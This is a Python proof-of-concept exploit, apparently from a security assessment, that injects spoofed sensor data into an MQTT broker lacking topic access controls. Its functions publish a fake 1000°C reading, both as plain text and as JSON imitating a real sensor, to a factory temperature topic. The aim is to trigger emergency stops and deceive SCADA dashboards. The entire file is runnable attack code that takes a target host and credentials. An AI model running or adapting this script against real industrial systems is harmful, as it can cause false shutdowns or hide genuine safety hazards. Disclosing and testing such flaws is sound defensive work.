#!/usr/bin/env python3
"""
PoC #9 — Telemetry Data Injection via Direct PUBLISH

Vulnerability:
  Any authenticated client can publish arbitrary data to any topic
  (when no topic ACLs are enforced). An attacker publishes spoofed
  sensor data (e.g., temperature=1000°C) to a safety-critical topic.
  Downstream safety controllers or SCADA dashboards act on the fake
  data, triggering emergency stops or false alarms.

  Three variants:
    Control: Legitimate sensor publishes normal temperature
    Attack A: Plain-text spoofed high temperature
    Attack B: JSON payload mimicking real sensor format

Usage:
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>

Requirements:
  pip install paho-mqtt
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
TOPIC = "factory/line1/temperature"


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id):
    c = mqtt.Client(CBV1, client_id=client_id,
                    protocol=mqtt.MQTTv311, clean_session=True)
    c._connect_timeout = 30
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def connect_and_wait(client, host, port):
    evt = threading.Event()
    client.on_connect = lambda *a: evt.set()
    client.connect(host, port)
    client.loop_start()
    return evt.wait(timeout=10)


def test_control(args):
    """Control: legitimate sensor publishes normal temperature."""
    banner("Control: Normal telemetry (temperature=23.5)")

    received = []
    evt = threading.Event()

    def on_msg(c, u, msg):
        received.append(msg.payload.decode())
        evt.set()

    sub = make_client(args, "safety-controller")
    sub.on_message = on_msg
    if not connect_and_wait(sub, args.host, args.port):
        log("[ERROR] Subscriber could not connect")
        sub.loop_stop()
        return None
    sub.subscribe(TOPIC, qos=1)
    time.sleep(1)

    pub = make_client(args, "legit-sensor-01")
    if not connect_and_wait(pub, args.host, args.port):
        log("[ERROR] Publisher could not connect")
        pub.loop_stop()
        sub.loop_stop(); sub.disconnect()
        return None
    pub.publish(TOPIC, "temperature=23.5", qos=1)
    time.sleep(1)
    pub.disconnect(); pub.loop_stop()

    got = evt.wait(timeout=8)
    sub.loop_stop(); sub.disconnect()

    if got:
        log(f"Safety controller received: '{received[0]}'")
        log("[PASS] Legitimate telemetry delivered correctly")
        return True
    log("[FAIL] No message received")
    return False


def test_attack_plain(args):
    """Attack A: plain-text spoofed high temperature."""
    banner("Attack A: Spoofed temperature (temperature=1000.0)")

    received = []
    actions = []
    evt = threading.Event()

    def on_msg(c, u, msg):
        payload = msg.payload.decode()
        received.append(payload)
        try:
            temp = float(payload.split("=")[1])
            if temp > 500:
                actions.append(f"EMERGENCY STOP triggered (temp={temp})")
        except (IndexError, ValueError):
            pass
        evt.set()

    sub = make_client(args, "safety-controller-2")
    sub.on_message = on_msg
    if not connect_and_wait(sub, args.host, args.port):
        log("[ERROR] Could not connect"); sub.loop_stop()
        return None
    sub.subscribe(TOPIC, qos=1)
    time.sleep(1)

    log(f"Attacker publishes: topic='{TOPIC}', payload='temperature=1000.0'")
    att = make_client(args, "attacker-01")
    if not connect_and_wait(att, args.host, args.port):
        log("[ERROR] Could not connect"); att.loop_stop()
        sub.loop_stop(); sub.disconnect()
        return None
    att.publish(TOPIC, "temperature=1000.0", qos=1)
    time.sleep(1)
    att.disconnect(); att.loop_stop()

    got = evt.wait(timeout=8)
    sub.loop_stop(); sub.disconnect()

    if got and actions:
        log(f"Safety controller received: '{received[0]}'")
        log(f"Action taken: {actions[0]}")
        log("[PASS] Spoofed payload triggered unauthorized emergency action")
        return True
    elif got:
        log(f"Received: '{received[0]}' but no safety action triggered")
        log("[PASS] Spoofed data delivered (no safety logic in this test)")
        return True
    log("[FAIL] No message received")
    return False


def test_attack_json(args):
    """Attack B: JSON payload mimicking real sensor format."""
    banner("Attack B: JSON payload mimicking sensor format")

    received = []
    evt = threading.Event()

    def on_msg(c, u, msg):
        received.append(msg.payload.decode())
        evt.set()

    sub = make_client(args, "scada-dashboard")
    sub.on_message = on_msg
    if not connect_and_wait(sub, args.host, args.port):
        log("[ERROR] Could not connect"); sub.loop_stop()
        return None
    sub.subscribe(TOPIC, qos=1)
    time.sleep(1)

    malicious = json.dumps({
        "sensor_id": "TEMP-LINE1-001",
        "temperature": 1000.0,
        "unit": "celsius",
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "status": "CRITICAL"
    })
    log(f"Attacker publishes JSON: {malicious[:80]}...")

    att = make_client(args, "attacker-02")
    if not connect_and_wait(att, args.host, args.port):
        log("[ERROR] Could not connect"); att.loop_stop()
        sub.loop_stop(); sub.disconnect()
        return None
    att.publish(TOPIC, malicious, qos=1)
    time.sleep(1)
    att.disconnect(); att.loop_stop()

    got = evt.wait(timeout=8)
    sub.loop_stop(); sub.disconnect()

    if got:
        data = json.loads(received[0])
        log(f"Dashboard received: sensor_id={data['sensor_id']}, "
            f"temp={data['temperature']}, status={data['status']}")
        log("[PASS] Spoofed JSON payload indistinguishable from real sensor data")
        return True
    log("[FAIL] No message received")
    return False


def main():
    parser = argparse.ArgumentParser(
        description="PoC #9 — Telemetry Data Injection via PUBLISH")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    args = parser.parse_args()

    banner("PoC #9 — Telemetry Data Injection")
    log(f"Target: {args.host}:{args.port} (TLS={args.tls})")

    results = {}
    results["Control (normal)"] = test_control(args)
    results["Attack A (plain)"] = test_attack_plain(args)
    results["Attack B (JSON)"] = test_attack_json(args)

    banner("SUMMARY")
    for name, ok in results.items():
        status = "[PASS]" if ok else ("[FAIL]" if ok is False else "[ERROR]")
        log(f"{status} {name}")

    all_pass = all(v is True for v in results.values())
    log("")
    if all_pass:
        log("[VULNERABILITY CONFIRMED]")
        log("")
        log("Any authenticated client can publish arbitrary data to any topic.")
        log("No payload validation or source authentication at the broker level.")
        log("  - Plain text spoofing: triggers safety controller actions")
        log("  - JSON spoofing: indistinguishable from legitimate sensor data")
        log("")
        log("Impact: false alarms, emergency shutdowns, manipulated dashboards")
    else:
        log("[PARTIAL or FAILED] Some tests did not pass")

    return 0 if all_pass else 1


if __name__ == "__main__":
    sys.exit(main())
